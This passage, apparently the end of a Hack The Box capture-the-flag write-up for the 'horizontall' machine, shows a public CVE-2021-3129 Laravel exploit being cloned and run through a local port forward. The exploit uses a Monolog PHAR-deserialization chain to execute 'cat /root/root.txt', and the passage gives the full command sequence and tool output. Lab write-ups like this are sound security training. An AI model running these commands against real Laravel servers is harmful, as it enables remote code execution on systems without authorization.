![2021-11-05_12-33_1.png](https://s3-us-west-2.amazonaws.com/secure.notion-static.com/5990b49f-e0d9-4014-a316-46c5d1ee63d3/2021-11-05_12-33_1.png)

Now we see we have access to victim [localhost](http://localhost) thru our attackmachine.
Time to execute the exploit:

# Get root

```bash
git clone https://github.com/nth347/CVE-2021-3129_exploit           ─╯
Cloning into 'CVE-2021-3129_exploit'...
remote: Enumerating objects: 9, done.
remote: Counting objects: 100% (9/9), done.
remote: Compressing objects: 100% (8/8), done.
remote: Total 9 (delta 1), reused 3 (delta 0), pack-reused 0
Receiving objects: 100% (9/9), done.
Resolving deltas: 100% (1/1), done.

    ~/De/H/boxes/horizontall.htb   10.10.14.15 ─ at 12:27:37  ─╮
❯ cd CVE-2021-3129_exploit                                            ─╯
    ~/De/H/b/h/CVE-2021-3129_exploit  on   master   10.10.14.15 
❯ ls                                                                  ─╯
exploit.py  README.md
    ~/De/H/b/h/CVE-2021-3129_exploit  on   master   10.10.14.15 
❯ chmod +x exploit.py   

❯ python3 exploit.py http://127.0.0.1:8000 Monolog/RCE1 "cat /root/root.txt"
[i] Trying to clear logs
[+] Logs cleared
[i] PHPGGC not found. Cloning it
Cloning into 'phpggc'...
remote: Enumerating objects: 2673, done.
remote: Counting objects: 100% (1015/1015), done.
remote: Compressing objects: 100% (576/576), done.
remote: Total 2673 (delta 414), reused 883 (delta 308), pack-reused 1658
Receiving objects: 100% (2673/2673), 400.37 KiB | 1.26 MiB/s, done.
Resolving deltas: 100% (1056/1056), done.
[+] Successfully converted logs to PHAR
[+] PHAR deserialized. Exploited

f9xxxxxxxxxxxxxxxxxxxxxxxxxxxxcc

[i] Trying to clear logs
[+] Logs cleared
```

We got root.txt: f9xxxxxxxxxxxxxxxxxxxxxxxxxxxxcc